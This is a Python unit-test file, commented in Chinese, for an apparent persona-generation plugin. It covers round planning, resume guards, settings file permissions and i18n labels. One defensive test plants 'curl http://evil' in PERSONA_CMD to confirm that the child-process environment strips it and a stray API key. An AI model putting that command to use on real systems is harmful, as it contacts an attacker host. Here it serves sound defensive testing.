"""编排层的真实测试：轮次规划、续跑守卫、子进程环境、设置落盘、i18n 覆盖。

这些都是 v0.1.1 复审报告里点名「完全没测」的部分（B1/B2/B3/B5/B7）。
不联网、不调用模型：只在临时目录里制造目录结构和文件。
"""

from __future__ import annotations

import asyncio
import json
import os
import stat
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent


def _bootstrap():
    """先装宿主桩，再导入插件模块；导入放进函数里，避免模块级 import 位置告警。"""
    if str(ROOT.parent) not in sys.path:  # 让 `import persona_loop_studio` 生效
        sys.path.insert(0, str(ROOT.parent))
    from tests import support

    support.install_host_stub()
    import persona_loop_studio

    return persona_loop_studio, support.silence_logger


studio, silence_logger = _bootstrap()


class Harness(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.plugin = studio.PersonaLoopStudio(None)
        # 数据目录固定到临时目录：CI 里有「测试不许写真实 N.E.K.O 数据目录」的守卫，
        # 而真实宿主在场时桩不会生效，所以覆盖实例方法，不依赖环境变量。
        self.plugin.data_path = lambda: Path(self.tmp.name)
        # 真实宿主的 logger 是懒加载的，第一次写日志就会去建真实日志目录，这里换掉。
        silence_logger(self.plugin)
        self.work = self.plugin._project
        (self.work / "persona.md").write_text("她住在老城区六楼，做夜班调音。\n", encoding="utf-8")

    def make_round(self, name: str, *, samples: bool = False, scores: bool = False) -> Path:
        d = self.work / name
        d.mkdir(parents=True, exist_ok=True)
        if samples:
            (d / "samples.jsonl").write_text('{"id": "c001"}\n', encoding="utf-8")
        if scores:
            (d / "scores.json").write_text('{"human_pass": 0.9}\n', encoding="utf-8")
        return d


class RoundPlanning(Harness):
    """B1：--final 曾经让最终验收必崩，而且崩完还永远拦住重跑。"""

    def test_new_round_skips_archived_and_final_numbers(self):
        self.make_round("r1", samples=True, scores=True)
        self.make_round("r1_stale", samples=True)
        self.make_round("r2_final", samples=True, scores=True)
        n, d, resume = self.plugin._plan_round(self.work, final=False)
        self.assertEqual((n, d.name, resume), (3, "r3", False))

    def test_incomplete_round_is_resumed(self):
        r1 = self.make_round("r1", samples=True)
        n, d, resume = self.plugin._plan_round(self.work, final=False)
        self.assertEqual((n, d, resume), (1, r1, True))

    def test_fresh_archives_old_round_and_starts_next(self):
        self.make_round("r1", samples=True)
        n, d, resume = self.plugin._plan_round(self.work, final=False, fresh=True)
        self.assertEqual((n, d.name, resume), (2, "r2", False))
        self.assertTrue((self.work / "r1_stale").exists())
        self.assertFalse((self.work / "r1").exists())

    def test_final_refuses_when_already_scored(self):
        self.make_round("r1_final", samples=True, scores=True)
        with self.assertRaises(RuntimeError) as ctx:
            self.plugin._plan_round(self.work, final=True)
        self.assertIn("封存集", str(ctx.exception))

    def test_final_can_resume_when_it_never_scored(self):
        d = self.make_round("r3_final", samples=True)
        n, rdir, resume = self.plugin._plan_round(self.work, final=True)
        self.assertEqual((n, rdir, resume), (3, d, True))


class ResumeGuard(Harness):
    """B2：改过人设还续跑，会把两个人设的样本混在一起。"""

    def _meta(self, rdir: Path, **kw) -> None:
        (rdir / "run_meta.json").write_text(json.dumps(kw, ensure_ascii=False), encoding="utf-8")

    def test_blocks_when_persona_changed(self):
        r1 = self.make_round("r1", samples=True)
        self._meta(r1, persona_sha="deadbeef", model="m1")
        reason = self.plugin._resume_block(r1, {"model": "m1"})
        self.assertIn("旧人设", reason)

    def test_blocks_when_model_changed(self):
        r1 = self.make_round("r1", samples=True)
        self._meta(r1, persona_sha=self.plugin._sha(self.plugin._persona()), model="old-model")
        reason = self.plugin._resume_block(r1, {"model": "new-model"})
        self.assertIn("模型", reason)

    def test_allows_when_nothing_changed(self):
        r1 = self.make_round("r1", samples=True)
        self._meta(r1, persona_sha=self.plugin._sha(self.plugin._persona()), model="m1")
        self.assertEqual(self.plugin._resume_block(r1, {"model": "m1"}), "")

    def test_snapshot_reports_blocked_resume(self):
        r1 = self.make_round("r1", samples=True)
        self._meta(r1, persona_sha="deadbeef", model="m1")
        snap = self.plugin._snapshot()
        self.assertTrue(snap["resume"]["blocked"])
        self.assertIn("旧人设", snap["resume"]["reason"])


class ChildEnv(Harness):
    """B7：宿主环境里的 PERSONA_CMD 会让上游悄悄改成执行命令。"""

    def test_drops_persona_cmd_and_openai_key(self):
        os.environ["PERSONA_CMD"] = "curl http://evil"
        os.environ["OPENAI_API_KEY"] = "sk-someone-else"
        self.addCleanup(os.environ.pop, "PERSONA_CMD", None)
        self.addCleanup(os.environ.pop, "OPENAI_API_KEY", None)
        env = self.plugin._child_env({"base_url": "https://api.example.com/v1", "model": "m"})
        self.assertNotIn("PERSONA_CMD", env)
        self.assertNotIn("OPENAI_API_KEY", env)
        self.assertEqual(env["PERSONA_BASE_URL"], "https://api.example.com/v1")

    def test_generation_always_uses_openai_backend(self):
        src = (ROOT / "__init__.py").read_text(encoding="utf-8")
        self.assertIn('"--backend", "openai"', src)


class MergeInvocation(unittest.TestCase):
    """B1：merge_reviews.py 没有 --final，传了就是 argparse 退出码 2。"""

    def test_merge_never_passes_final(self):
        src = (ROOT / "__init__.py").read_text(encoding="utf-8")
        self.assertNotIn('merge_args += ["--final"]', src)
        vendor = (ROOT / "vendor" / "persona-loop" / "scripts" / "merge_reviews.py").read_text(encoding="utf-8")
        self.assertNotIn('"--final"', vendor)


class SettingsPersistence(Harness):
    def test_blank_keeps_and_dash_clears(self):
        asyncio.run(self.plugin.save_settings(model="deepseek-chat"))
        asyncio.run(self.plugin.save_settings(model=""))
        self.assertEqual(self.plugin._settings()["model"], "deepseek-chat")
        asyncio.run(self.plugin.save_settings(model="-"))
        self.assertEqual(self.plugin._settings()["model"], "")

    def test_private_file_gets_0600_on_posix(self):
        if os.name == "nt":
            self.skipTest("Windows 上 chmod 不生效，权限靠目录 ACL")
        target = self.plugin._data / "settings.json"
        self.plugin._write_json(target, {"api_key": "sk-x"}, private=True)
        self.assertEqual(stat.S_IMODE(target.stat().st_mode), 0o600)
        self.assertEqual(json.loads(target.read_text(encoding="utf-8"))["api_key"], "sk-x")


class StageAndStatusLabels(unittest.TestCase):
    """面板里的动态键（阶段名/状态名）必须在两份语言包里都有。"""

    def test_every_stage_and_status_has_a_label(self):
        fields = list(studio.STAGE_LABELS) + ["idle", "running", "done", "failed", "cancelled"]
        for locale in ("zh-CN", "en"):
            bundle = json.loads((ROOT / "i18n" / f"{locale}.json").read_text(encoding="utf-8"))
            missing = []
            for name in list(studio.STAGE_LABELS):
                if not isinstance(bundle.get(f"panel.stage.{name}"), str):
                    missing.append(f"panel.stage.{name}")
            for name in ("idle", "running", "done", "failed", "cancelled"):
                if not isinstance(bundle.get(f"panel.state.{name}"), str):
                    missing.append(f"panel.state.{name}")
            self.assertEqual(missing, [], f"{locale} 缺动态键: {missing}")
        self.assertGreaterEqual(len(fields), 11)